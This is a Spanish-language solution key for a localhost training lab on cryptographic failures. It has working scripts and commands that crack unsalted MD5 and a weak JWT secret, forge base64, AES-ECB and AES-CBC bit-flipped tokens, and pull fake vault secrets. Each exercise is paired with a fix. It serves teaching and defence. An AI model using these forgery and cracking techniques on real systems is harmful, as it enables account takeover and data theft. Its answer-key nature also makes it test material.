# Solucionario — CryptoVault Cryptographic Failures Lab
## OWASP A04:2025 · Cryptographic Failures

> **Advertencia:** Documento exclusivo para uso educativo en el laboratorio CryptoVault.

---

## Tabla de contenidos

1. [Configuración del entorno](#0-configuración-del-entorno)
2. [Ejercicio 1 — MD5 sin Salt](#ejercicio-1--md5-sin-salt--rainbow-tables)
3. [Ejercicio 2 — Base64 como "Cifrado"](#ejercicio-2--base64-como-cifrado--token-sin-integridad)
4. [Ejercicio 3 — AES-ECB Cut and Paste](#ejercicio-3--aes-ecb-cut-and-paste-attack)
5. [Ejercicio 4 — JWT Secreto Débil](#ejercicio-4--jwt-con-secreto-hmac-débil)
6. [Ejercicio 5 — AES-CBC Bit Flip](#ejercicio-5--aes-cbc-bit-flip-attack)
7. [Resumen y correcciones](#resumen-y-correcciones)

---

## 0. Configuración del entorno

```bash
cd crypto-lab && ./start.sh
# http://localhost:5002  (IDOR=5000, SecConfig=5001, Crypto=5002)
```

### Usuarios

| ID | Usuario  | Contraseña | Hash MD5                           |
|----|----------|------------|------------------------------------|
| 1  | admin    | admin      | `21232f297a57a5a743894a0e4a801fc3` |
| 2  | alice    | alice123   | `7abdccbea8473767e91378e37850d296` |
| 3  | bob      | password   | `5f4dcc3b5aa765d61d8327deb882cf99` |
| 4  | charlie  | 12345      | `827ccb0eea8a706c4c34a16891f84e7b` |
| 5  | diana    | qwerty     | `d8578edf8458ce06fbc5bb76a58c5ca4` |

### Tokens devueltos por el login

El endpoint `POST /api/auth/login` devuelve 4 tokens, uno por ejercicio:

```json
{
  "token":        "eyJ...",     // EJ4: JWT firmado con secreto débil "secret"
  "secure_token": "eyJ...",     // EJ2: base64(JSON) sin HMAC
  "ecb_ticket":   "ac27...",    // EJ3: AES-ECB 2 bloques
  "cbc_token":    "c842..."     // EJ5: hex(IV + AES-CBC ciphertext)
}
```

---

## Ejercicio 1 — MD5 sin Salt / Rainbow Tables

### Concepto

**MD5 sin salt** tiene tres debilidades críticas:
1. **Velocidad:** GPU moderna → >10 mil millones de hashes MD5/segundo
2. **Determinismo:** misma contraseña = mismo hash siempre → rainbow tables
3. **Sin sal:** dos usuarios con la misma contraseña tienen el mismo hash → se descubre con un solo crack

### Solución

#### Paso 1 — Obtener los hashes del endpoint de debug

```http
GET /api/debug/hashes HTTP/1.1
Host: localhost:5002
(Sin autenticación)
```

Respuesta:

```json
{
  "users": [
    {"username": "admin",   "password_hash": "21232f297a57a5a743894a0e4a801fc3", "hash_algo": "md5"},
    {"username": "alice",   "password_hash": "7abdccbea8473767e91378e37850d296", "hash_algo": "md5"},
    {"username": "bob",     "password_hash": "5f4dcc3b5aa765d61d8327deb882cf99", "hash_algo": "md5"},
    {"username": "charlie", "password_hash": "827ccb0eea8a706c4c34a16891f84e7b", "hash_algo": "md5"},
    {"username": "diana",   "password_hash": "d8578edf8458ce06fbc5bb76a58c5ca4", "hash_algo": "md5"}
  ]
}
```

#### Paso 2 — Crackear con CrackStation (online)

1. Ir a **https://crackstation.net**
2. Pegar los 5 hashes (uno por línea)
3. Resolver CAPTCHA y hacer clic en **Crack Hashes**

Resultados inmediatos (todos están en la base de datos de rainbow tables):

| Hash MD5                           | Contraseña |
|------------------------------------|------------|
| `21232f297a57a5a743894a0e4a801fc3` | `admin`    |
| `7abdccbea8473767e91378e37850d296` | `alice123` |
| `5f4dcc3b5aa765d61d8327deb882cf99` | `password` |
| `827ccb0eea8a706c4c34a16891f84e7b` | `12345`    |
| `d8578edf8458ce06fbc5bb76a58c5ca4` | `qwerty`   |

#### Paso 3 — Crackear con hashcat (offline)

```bash
# Guardar hashes en un archivo
cat > hashes.txt << 'EOF'
21232f297a57a5a743894a0e4a801fc3
7abdccbea8473767e91378e37850d296
5f4dcc3b5aa765d61d8327deb882cf99
827ccb0eea8a706c4c34a16891f84e7b
d8578edf8458ce06fbc5bb76a58c5ca4
EOF

# Ataque de diccionario con rockyou.txt
hashcat -a 0 -m 0 hashes.txt /usr/share/wordlists/rockyou.txt

# Resultado esperado:
# 21232f297a57a5a743894a0e4a801fc3:admin
# 5f4dcc3b5aa765d61d8327deb882cf99:password
# 827ccb0eea8a706c4c34a16891f84e7b:12345
# d8578edf8458ce06fbc5bb76a58c5ca4:qwerty
```

### Por qué es vulnerable

```python
# ❌ Vulnerable — MD5 sin salt, mismo hash para misma contraseña
def hash_password(password):
    return hashlib.md5(password.encode()).hexdigest()

# ✅ Corrección — bcrypt con salt automático por usuario
import bcrypt
def hash_password(password):
    return bcrypt.hashpw(password.encode(), bcrypt.gensalt()).decode()

def verify_password(password, stored_hash):
    return bcrypt.checkpw(password.encode(), stored_hash.encode())
```

---

## Ejercicio 2 — Base64 como "Cifrado" / Token sin Integridad

### Concepto

**Base64 es codificación, no cifrado.** Cualquier persona puede revertirlo sin clave. Un token de sesión en base64 puro sin HMAC permite:
- Leer datos sensibles del payload (SSN, tarjeta de crédito)
- Modificar el payload (cambiar `role`) y re-encodificarlo
- El servidor acepta el token modificado porque no verifica integridad

### Solución

#### Paso 1 — Obtener el secure_token del login

```http
POST /api/auth/login HTTP/1.1
Content-Type: application/json

{"username": "alice", "password": "alice123"}
```

Respuesta (campo `secure_token`):
```
eyJ1c2VyX2lkIjogMiwgInVzZXJuYW1lIjogImFsaWNlIiwgInJvbGUiOiAidXNlciIsICJlbWFpbCI6ICJhbGljZUBjcnlwdG92YXVsdC5sb2NhbCIsICJzc24iOiAiMTIzLTQ1LTY3ODkiLCAiY3JlZGl0X2NhcmQiOiAiNDUzMi0xMjM0LTU2NzgtOTAxMiJ9
```

#### Paso 2 — Decodificar en Burp Decoder

1. Ir a la pestaña **Decoder** de Burp Suite
2. Pegar el token
3. Click en **Decode as → Base64**

Resultado (JSON en claro):

```json
{
  "user_id": 2,
  "username": "alice",
  "role": "user",
  "email": "alice@cryptovault.local",
  "ssn": "123-45-6789",
  "credit_card": "4532-1234-5678-9012"
}
```

> **Datos sensibles expuestos:** SSN `123-45-6789` y tarjeta `4532-1234-5678-9012` están en claro.

#### Paso 3 — Modificar el payload y re-encodificar

1. Cambiar `"role": "user"` → `"role": "admin"`
2. En Decoder: **Encode as → Base64**

Nuevo JSON:
```json
{"user_id": 2, "username": "alice", "role": "admin", "email": "alice@cryptovault.local", "ssn": "123-45-6789", "credit_card": "4532-1234-5678-9012"}
```

Token forjado (base64 del JSON modificado):
```
eyJ1c2VyX2lkIjogMiwgInVzZXJuYW1lIjogImFsaWNlIiwgInJvbGUiOiAiYWRtaW4iLCAiZW1haWwiOiAiYWxpY2VAY3J5cHRvdmF1bHQubG9jYWwiLCAic3NuIjogIjEyMy00NS02Nzg5IiwgImNyZWRpdF9jYXJkIjogIjQ1MzItMTIzNC01Njc4LTkwMTIifQ==
```

#### Paso 4 — Enviar el token forjado

```http
GET /api/token/verify HTTP/1.1
Host: localhost:5002
X-Secure-Token: eyJ1c2VyX2lkIjogMiwg...CJhZG1pbiJ9
```

Respuesta HTTP 200:

```json
{
  "message": "Token aceptado",
  "your_role": "admin",
  "admin_vault": [
    {"key": "VAULT_MASTER_KEY",  "value": "VLT-MASTER-XK29-CLASSIFIED-2025"},
    {"key": "SERVER_BACKUP_KEY", "value": "BAK-7f3a9c2b-1d4e-6f8a-prod"},
    {"key": "PROD_DB_PASSWORD",  "value": "Pr0d_DB_S3cr3t_2025!"}
  ]
}
```

### Script Python

```python
import base64, json, urllib.request

# Decodificar el token original
token = "eyJ1c2VyX2lkIjogMiwgInVzZXJuYW1lIjogImFsaWNlIi4uLn0="
data = json.loads(base64.b64decode(token))
print("SSN:", data['ssn'])       # 123-45-6789
print("CC:", data['credit_card']) # 4532-1234-5678-9012

# Forjar con role=admin
data['role'] = 'admin'
forged = base64.b64encode(json.dumps(data).encode()).decode()

req = urllib.request.Request(
    'http://localhost:5002/api/token/verify',
    headers={'X-Secure-Token': forged}
)
print(json.loads(urllib.request.urlopen(req).read())['your_role'])  # admin
```

### Corrección

```python
# ❌ Vulnerable — base64 sin firma
token = base64.b64encode(json.dumps(payload).encode()).decode()

# ✅ Corrección — JWT con firma HMAC-SHA256
import jwt
token = jwt.encode(payload, SECRET_KEY, algorithm='HS256')
# El servidor verifica la firma antes de aceptar el payload
```

---

## Ejercicio 3 — AES-ECB Cut and Paste Attack

### Concepto

En **AES-ECB** cada bloque de 16 bytes se cifra independientemente con la misma clave, sin IV ni encadenamiento. La propiedad fundamental:

```
ECB(K, P) = ECB(K, P)  siempre — deterministico sin contexto
```

Esto permite el ataque **cut-and-paste**: si el atacante puede:
1. Cifrar el bloque que le interesa (usando el oracle)
2. Sustituirlo en el ciphertext de otro mensaje

El servidor descifra cada bloque por separado y no detecta la sustitución.

### Estructura del ticket

```
Ticket = Bloque0 (16 bytes) + Bloque1 (16 bytes)
         ↓                    ↓
Plaintext: "access_level=0  " + "username=alice  "
Cifrado:    ECB(K, "access_level=0  ") + ECB(K, "username=alice  ")
Hex:        [chars 0–31]                + [chars 32–63]
```

### Solución

#### Paso 1 — Obtener tu ticket (access_level=0)

```http
GET /api/ecb/ticket HTTP/1.1
Authorization: Bearer <tu_jwt>
```

```json
{
  "ticket": "ac2747120d73d5635a51aeb53e3ec7ab556d8ea5dcbcf7c071e57bb1db332a56",
  "structure": {
    "bloque_0_hex": "ac2747120d73d5635a51aeb53e3ec7ab",
    "bloque_1_hex": "556d8ea5dcbcf7c071e57bb1db332a56",
    "bloque_0_plain": "access_level=0  ",
    "bloque_1_plain": "username=alice  "
  }
}
```

> **Guarda el Bloque 1** (chars 32–63): es tu username cifrado y lo necesitarás en el ticket forjado.

#### Paso 2 — Usar el oracle ECB para cifrar "access_level=1  "

```http
POST /api/ecb/oracle HTTP/1.1
Content-Type: application/json

{"data": "access_level=1  "}
```

> Nota: son exactamente **16 bytes** — `access_level=1` (14 chars) + 2 espacios.

```json
{
  "plaintext":      "access_level=1  ",
  "ciphertext_hex": "8d88ab451e4eb4385ebe4c5a54609d9f"
}
```

#### Paso 3 — Construir el ticket forjado

```
ticket_forjado = oracle_result + bloque_1_de_tu_ticket
               = "8d88ab451e4eb4385ebe4c5a54609d9f" + "556d8ea5dcbcf7c071e57bb1db332a56"
               = "8d88ab451e4eb4385ebe4c5a54609d9f556d8ea5dcbcf7c071e57bb1db332a56"
```

Al descifrar:
- **Bloque 0**: `ECB_D(K, "8d88ab45...")` = `"access_level=1  "` ← forjado
- **Bloque 1**: `ECB_D(K, "556d8ea5...")` = `"username=alice  "` ← original

#### Paso 4 — Acceder al vault

```http
GET /api/ecb/vault?ticket=8d88ab451e4eb4385ebe4c5a54609d9f556d8ea5dcbcf7c071e57bb1db332a56 HTTP/1.1
```

```json
{
  "message": "ECB Vault desbloqueado",
  "username": "alice",
  "vault": [
    {"key": "VAULT_MASTER_KEY", "value": "VLT-MASTER-XK29-CLASSIFIED-2025"},
    {"key": "PROD_DB_PASSWORD", "value": "Pr0d_DB_S3cr3t_2025!"}
  ]
}
```

### Script Python completo

```python
import requests

BASE = "http://localhost:5002"

# Login
session = requests.Session()
r = session.post(f"{BASE}/api/auth/login", json={"username":"alice","password":"alice123"})
token = r.json()['token']
headers = {"Authorization": f"Bearer {token}"}

# Mi ticket (access_level=0)
ticket = session.get(f"{BASE}/api/ecb/ticket", headers=headers).json()['ticket']
blk1 = ticket[32:64]  # bloque 1: "username=alice  " cifrado

# Oracle: cifrar "access_level=1  "
oracle = session.post(f"{BASE}/api/ecb/oracle",
    json={"data": "access_level=1  "}).json()['ciphertext_hex']

# Ticket forjado
forged = oracle + blk1

# Vault!
r = session.get(f"{BASE}/api/ecb/vault?ticket={forged}")
print(r.json()['vault'][0])  # {'key': 'VAULT_MASTER_KEY', 'value': 'VLT-...'}
```

### Por qué ECB es vulnerable

```
ECB sin IV:   P1 P2 P3    → C1 C2 C3    (C1=C2=C3 si P1=P2=P3)
CBC con IV:   P1 P2 P3    → C1 C2 C3    (C1≠C2≠C3 incluso si P1=P2=P3)
```

```python
# ❌ Vulnerable
cipher = AES.new(key, AES.MODE_ECB)

# ✅ Corrección — AES-CBC con IV aleatorio por mensaje
from Crypto.Random import get_random_bytes
iv = get_random_bytes(16)
cipher = AES.new(key, AES.MODE_CBC, iv)
# Adjuntar IV al ciphertext para descifrado: iv + ciphertext
```

---

## Ejercicio 4 — JWT con Secreto HMAC Débil

### Concepto

Un JWT firmado con HMAC-SHA256 es seguro si y solo si el secreto es **largo y aleatorio**. Con un secreto débil como `"secret"`:

- El secreto puede atacarse **offline** (sin acceder al servidor)
- hashcat: **~10 mil millones intentos/segundo** con una GPU moderna
- El secreto `"secret"` está en el **puesto 1** de rockyou.txt

### Solución

#### Paso 1 — Extraer el JWT del login

```http
POST /api/auth/login HTTP/1.1
Content-Type: application/json

{"username": "alice", "password": "alice123"}
```

Campo `token`:
```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyX2lkIjoyLCJ1c2VybmFtZSI6ImFsaWNlIiwicm9sZSI6InVzZXIiLCJleHAiOjE3NDAwMDAwMDB9.FIRMA
```

#### Paso 2 — Decodificar el header y payload (sin verificar)

En Burp **Decoder** → base64url decode de la segunda parte (payload):

```json
{
  "user_id": 2,
  "username": "alice",
  "role": "user",
  "exp": 1740000000
}
```

#### Paso 3 — Crackear el secreto HMAC con hashcat

```bash
# Guardar el token
echo "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyX2lkIjoyLCJ1c2VybmFtZSI6ImFsaWNlIiwicm9sZSI6InVzZXIiLCJleHAiOjE3NDAwMDAwMDB9.FIRMA" > token.jwt

# Ataque con hashcat (modo 16500 = JWT)
hashcat -a 0 -m 16500 token.jwt /usr/share/wordlists/rockyou.txt --force

# Resultado:
# eyJ...:secret
# Secreto encontrado: "secret"
```

**Alternativa con jwt_tool:**
```bash
python3 jwt_tool.py <token> -C -d /usr/share/wordlists/rockyou.txt
# [+] secret is the CORRECT key!
```

**Alternativa online:** https://jwt.io → pegar token → campo "secret" → verificar

#### Paso 4 — Forjar un nuevo JWT con role:admin

En **jwt.io** o con PyJWT:

```python
import jwt, datetime

# Secreto crackeado
SECRET = "secret"

# Nuevo payload con role=admin
payload = {
    "user_id":  2,
    "username": "alice",
    "role":     "admin",
    "exp":      9999999999
}

forged_token = jwt.encode(payload, SECRET, algorithm="HS256")
print(forged_token)
```

#### Paso 5 — Acceder al admin vault

```http
GET /api/vault/admin HTTP/1.1
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyX2lkIjoyLCJ1c2VybmFtZSI6ImFsaWNlIiwicm9sZSI6ImFkbWluIiwiZXhwIjo5OTk5OTk5OTk5fQ.NUEVA_FIRMA
```

```json
{
  "message":    "Admin vault desbloqueado mediante JWT con secreto crackeado",
  "secret_used": "secret",
  "vault": [
    {"key": "VAULT_MASTER_KEY",    "value": "VLT-MASTER-XK29-CLASSIFIED-2025"},
    {"key": "SERVER_BACKUP_KEY",   "value": "BAK-7f3a9c2b-1d4e-6f8a-prod"},
    {"key": "PROD_DB_PASSWORD",    "value": "Pr0d_DB_S3cr3t_2025!"},
    {"key": "AWS_ROOT_KEY",        "value": "AKIA-ROOT-EXAMPLE-VAULT-KEY"}
  ],
  "users": [
    {"username": "admin",   "password_hash": "21232f297a57a5a743894a0e4a801fc3"},
    ...
  ]
}
```

### Corrección

```python
# ❌ Vulnerable — secreto débil
SECRET_KEY = "secret"

# ✅ Corrección — secreto criptográficamente aleatorio
import os
SECRET_KEY = os.urandom(32).hex()  # 256 bits de entropía

# En producción: cargar desde variable de entorno, nunca hardcodeado
SECRET_KEY = os.environ['JWT_SECRET']  # mínimo 32 bytes aleatorios
```

---

## Ejercicio 5 — AES-CBC Bit Flip Attack

### Concepto matemático

AES-CBC descifra así:
```
P[i] = AES_D(C[i]) ⊕ C[i-1]
P[0] = AES_D(C[0]) ⊕ IV
```

Si modificamos `IV[j]`:
```
P[0][j]_nuevo = AES_D(C[0])[j] ⊕ IV[j]_nuevo
              = AES_D(C[0])[j] ⊕ (IV[j] ⊕ delta)
              = P[0][j]_original ⊕ delta
```

Para cambiar específicamente `P[0][7]` de `'0'` (0x30) a `'1'` (0x31):
```
delta = '0' ⊕ '1' = 0x30 ⊕ 0x31 = 0x01
```

**No se necesita conocer la clave AES.** Solo el valor original del byte a modificar.

### Estructura del token

```
Plaintext: "access=0&username=alice&role=user"
           pos: 0123456789...

Bloque 0 (bytes 0-15):  "access=0&userna"
                                  ↑
                            byte 7 = '0' (0x30)

Token = hex(IV[16 bytes] + C0[16 bytes] + C1[16 bytes] + C2[16 bytes])
        chars 0-31         chars 32-63    chars 64-95    chars 96-127

IV[7] = chars [14:16] del token
```

### Solución

#### Paso 1 — Obtener el token CBC

```http
GET /api/cbc/token HTTP/1.1
Authorization: Bearer <tu_jwt>
```

```json
{
  "token":   "c842ac13489a396832bf1f167d9f3141...",
  "format":  "hex(IV[16 bytes] + ciphertext)",
  "attack_hint": {
    "target_byte":  "Byte 7 del token (IV[7]) protege el carácter '0' en 'access=0'",
    "xor_amount":   "0x30 XOR 0x31 = 0x01",
    "operation":    "token[14:16] XOR 0x01"
  }
}
```

**Token de ejemplo:** `c842ac13489a396832bf1f167d9f3141...` (128 chars hex)

- IV = chars `[0:32]` = `c842ac13489a396832bf1f167d9f3141`
- IV[7] = chars `[14:16]` = `68`

#### Paso 2 — Calcular el bit flip

```
IV[7] original = 0x68
XOR value      = 0x01
IV[7] nuevo    = 0x68 ⊕ 0x01 = 0x69
```

Modificar en Burp **Decoder**:
1. Pegar el token
2. **Decode as → Hex** → ver bytes crudos
3. Localizar el byte 7 (posición 14-15 en hex string)
4. Cambiar `68` → `69` (XOR con 0x01)
5. **Encode as → Hex** → copiar el token modificado

**Alternativa Python:**
```python
token    = "c842ac13489a396832bf1f167d9f3141..."
chars    = list(token)
iv7_orig = int(token[14:16], 16)       # 0x68
iv7_new  = iv7_orig ^ 0x01              # 0x69
chars[14:16] = list(format(iv7_new, '02x'))
modified_token = ''.join(chars)
# chars 14-15: "68" → "69"
```

#### Paso 3 — Enviar el token modificado

```http
GET /api/cbc/resource?token=c842ac13489a3968<69>bf1f167d9f3141... HTTP/1.1
(chars 14-15 cambiados de "68" a "69")
```

Respuesta HTTP 200:

```json
{
  "message":          "Recurso clasificado desbloqueado via CBC bit flip",
  "username":         "alice",
  "access":           "1",
  "classified_vault": [
    {"key": "VAULT_MASTER_KEY", "value": "VLT-MASTER-XK29-CLASSIFIED-2025"},
    {"key": "PROD_DB_PASSWORD", "value": "Pr0d_DB_S3cr3t_2025!"}
  ],
  "attack_success": "CBC bit flip: IV[7] ^= 0x01 → 'access=0' → 'access=1'"
}
```

#### Por qué no hay padding error

El bit flip se aplica al **IV**, que afecta el **bloque 0** del plaintext:
- Modificar `IV[j]` solo cambia `P[0][j]`
- No modifica ningún bloque del ciphertext
- El padding está en el último bloque → no se ve afectado

Si hubiera modificado `C[0][j]`, sí afectaría al bloque 1 del plaintext (corrupción) pero no al padding. Si hubiera modificado `C[-1][j]` (último bloque cifrado), sí afectaría el padding → error 400 padding error.

### Script Python completo

```python
import requests

BASE = "http://localhost:5002"

# Login
r = requests.post(f"{BASE}/api/auth/login", json={"username":"alice","password":"alice123"})
d = r.json()
jwt_token  = d['token']
cbc_token  = d['cbc_token']

print(f"Token original:  {cbc_token[:32]}...")
print(f"IV[7] original: {cbc_token[14:16]} (hex)")

# Aplicar bit flip: IV[7] ^= 0x01
chars       = list(cbc_token)
iv7_orig    = int(cbc_token[14:16], 16)
iv7_new     = iv7_orig ^ 0x01
chars[14:16] = list(format(iv7_new, '02x'))
modified    = ''.join(chars)

print(f"IV[7] nuevo:    {modified[14:16]} (hex)")

# Enviar al servidor
r = requests.get(f"{BASE}/api/cbc/resource?token={modified}")
print(r.status_code, r.json().get('access'), r.json().get('message'))
# 200 '1' 'Recurso clasificado desbloqueado via CBC bit flip'
```

### Corrección

```python
# ❌ Vulnerable — AES-CBC sin autenticación del ciphertext
# Cualquier modificación del IV o ciphertext no es detectada hasta descifrar

# ✅ Corrección opción A — AES-GCM (cifrado autenticado)
from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes

nonce  = get_random_bytes(12)
cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
ct, tag = cipher.encrypt_and_digest(plaintext)
# Cualquier modificación del ciphertext → error de autenticación al descifrar

# ✅ Corrección opción B — AES-CBC + HMAC (Encrypt-then-MAC)
import hmac, hashlib
ct  = encrypt_aes_cbc(key_enc, plaintext)
mac = hmac.new(key_mac, ct, hashlib.sha256).digest()
token = mac + ct  # verificar MAC antes de descifrar
```

---

## Resumen y correcciones

| # | Falla Criptográfica             | Dificultad   | Impacto                                 | Corrección                              |
|---|---------------------------------|--------------|-----------------------------------------|-----------------------------------------|
| 1 | MD5 sin salt                    | Fácil        | Contraseñas crackeadas en segundos      | bcrypt/argon2 con salt por usuario      |
| 2 | Base64 como "cifrado"           | Fácil-Medio  | Escalada de privilegios, PII expuesta   | JWT firmado o PASETO con HMAC           |
| 3 | AES-ECB (sin IV)                | Medio        | Cut-and-paste: forjar tokens válidos    | AES-CBC/GCM con IV aleatorio            |
| 4 | JWT secreto HMAC débil          | Medio-Difícil| Forjar cualquier token, impersonación   | Secreto ≥32 bytes aleatorios            |
| 5 | AES-CBC sin autenticación       | Difícil      | Modificar plaintext sin conocer la clave| AES-GCM o CBC+HMAC (Encrypt-then-MAC)  |

### Principios criptográficos fundamentales

```
1. Nunca implementar criptografía propia — usar librerías auditadas (libsodium, PyNaCl)
2. Hashing de contraseñas: bcrypt, scrypt o argon2 — NUNCA MD5/SHA1/SHA256
3. Codificación ≠ cifrado: base64/hex son reversibles sin clave
4. AES-ECB es SIEMPRE inseguro para datos de más de 16 bytes — usar CBC o GCM
5. AES-CBC requiere autenticación del ciphertext (Encrypt-then-MAC o usar GCM)
6. Claves y secretos: mínimo 256 bits de entropía, generados con CSPRNG
7. IVs/nonces: aleatorios y únicos por mensaje, nunca reutilizados
```

---

## Comandos rápidos

```bash
# Login y obtener todos los tokens
curl -s -X POST http://localhost:5002/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"alice","password":"alice123"}' | python3 -m json.tool

# EJ1 — Hashes sin auth
curl -s http://localhost:5002/api/debug/hashes | python3 -m json.tool

# EJ2 — Forge base64 token
python3 -c "
import base64, json
token = 'PEGAR_SECURE_TOKEN_AQUI'
d = json.loads(base64.b64decode(token))
d['role'] = 'admin'
print(base64.b64encode(json.dumps(d).encode()).decode())
"

# EJ3 — ECB cut and paste
TOKEN=$(curl -s -X POST http://localhost:5002/api/auth/login \
  -H "Content-Type: application/json" -d '{"username":"alice","password":"alice123"}' \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['token'])")
TICKET=$(curl -s http://localhost:5002/api/ecb/ticket -H "Authorization: Bearer $TOKEN" \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['ticket'])")
ORACLE=$(curl -s -X POST http://localhost:5002/api/ecb/oracle \
  -H "Content-Type: application/json" -d '{"data":"access_level=1  "}' \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['ciphertext_hex'])")
curl -s "http://localhost:5002/api/ecb/vault?ticket=${ORACLE}${TICKET:32:32}"

# EJ4 — JWT brute force (hashcat)
# hashcat -a 0 -m 16500 token.jwt /usr/share/wordlists/rockyou.txt

# EJ5 — CBC bit flip
CBC=$(curl -s -X POST http://localhost:5002/api/auth/login \
  -H "Content-Type: application/json" -d '{"username":"alice","password":"alice123"}' \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['cbc_token'])")
FLIPPED=$(python3 -c "
t = '$CBC'; c = list(t)
c[14:16] = list(format(int(t[14:16],16)^1,'02x'))
print(''.join(c))")
curl -s "http://localhost:5002/api/cbc/resource?token=$FLIPPED"
```

### Gestión Docker

```bash
./start.sh                      # Iniciar lab
docker compose logs -f          # Ver logs
docker compose down -v          # Resetear DB
```

---

*CryptoVault Lab — OWASP A04:2025 Cryptographic Failures · Clase de Burp Suite*
